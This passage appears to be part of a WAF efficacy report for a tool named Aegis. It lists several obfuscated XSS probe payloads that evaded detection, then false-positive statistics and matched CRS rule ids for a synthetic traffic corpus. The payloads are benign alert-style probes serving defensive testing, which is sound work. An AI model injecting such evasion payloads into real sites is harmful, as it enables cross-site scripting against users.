| attack-263 | owasp-api | rest | Plain | Plain | `alert.call(%20, "XSS");` |
| attack-264 | owasp-api | rest | Plain | Plain | `alert.apply(null, [1])` |
| attack-265 | owasp-api | soap | Plain | Plain | `confirm.call(null,1)` |
| attack-266 | owasp-api | soap | Plain | Plain | `alert.call(%20, "XSS");` |
| attack-267 | owasp-api | soap | Plain | Plain | `alert.apply(null, [1])` |

Each miss passed through to the echo (HTTP 200); no signature matched, which is the miss itself.

## Legitimate traffic (synthetic corpus, 62 requests across 7 categories)

- Allowed **41**, blocked **21** — false-positive rate **33.9%**
- Blocked by kind: `body_size_limit` 1, `multipart_guard` 8, `signature` 10, `unattributed` 2

| Category | Total | Allowed | Blocked |
| --- | ---: | ---: | ---: |
| GraphQL | 8 | 4 | 4 |
| Large body | 6 | 2 | 4 |
| Multipart upload | 8 | 0 | 8 |
| Non-ASCII | 8 | 8 | 0 |
| REST/JSON | 12 | 9 | 3 |
| Rich-text/HTML form | 10 | 8 | 2 |
| Webhook payload | 10 | 10 | 0 |

### False positives (21)

| corpus id | category | status | kind | matched rule ids |
| --- | --- | ---: | --- | --- |
| rest-004 | REST/JSON | 403 | signature | crs:911100, crs:949110, signal:managed_signature |
| rest-005 | REST/JSON | 403 | signature | crs:911100, crs:949110, signal:managed_signature |
| rest-006 | REST/JSON | 403 | signature | crs:911100, crs:949110, signal:managed_signature |
| gql-001 | GraphQL | 403 | signature | crs:932235, crs:942190, crs:949110, signal:managed_signature |
| gql-004 | GraphQL | 403 | signature | crs:942190, crs:949110, signal:managed_signature |
| gql-005 | GraphQL | 403 | signature | crs:932235, crs:942290, crs:949110, signal:managed_signature |
| gql-006 | GraphQL | 403 | signature | crs:942190, crs:949110, signal:managed_signature |
| mp-001 | Multipart upload | 403 | multipart_guard | custom:99 |
| mp-002 | Multipart upload | 403 | multipart_guard | custom:99 |
| mp-003 | Multipart upload | 403 | multipart_guard | custom:99 |
| mp-004 | Multipart upload | 403 | multipart_guard | custom:99 |
| mp-005 | Multipart upload | 403 | multipart_guard | custom:99 |
| mp-006 | Multipart upload | 403 | multipart_guard | custom:99 |
| mp-007 | Multipart upload | 403 | multipart_guard | custom:99 |
| mp-008 | Multipart upload | 403 | multipart_guard | custom:99 |
| form-003 | Rich-text/HTML form | 403 | signature | crs:932235, crs:932370, crs:949110, signal:managed_signature |
| form-005 | Rich-text/HTML form | 403 | signature | crs:941100, crs:941160, crs:949110, signal:managed_signature |
| large-001 | Large body | 400 | unattributed | waf:unspecified |
| large-003 | Large body | 403 | signature | crs:920420, crs:921150, crs:949110, signal:managed_signature |
| large-004 | Large body | 413 | body_size_limit | signal:signature_inspection_incomplete, inspection:body_limit |
| large-006 | Large body | 400 | unattributed | waf:unspecified |

`signature` = a CRS rule matched the payload. `multipart_guard` and
`body_size_limit` are the baseline policy's documented upload guards, not
payload signatures. `unattributed` = blocked with no rule recorded.

## Notes

- The stack is fully local and synthetic: `example.com` resolves to the Aegis container
  inside an isolated Compose network; the upstream is a logging echo. No real hosts,
  accounts or data are involved.
- Allowed requests were verified to reach the upstream; blocked requests were stopped by Aegis.
- Correlate any request with Aegis's own JSON logs via the `X-Request-ID` / `request_id` values above.
- Reproduce: `python3 tests/efficacy.py --out <dir>` from the repository root.
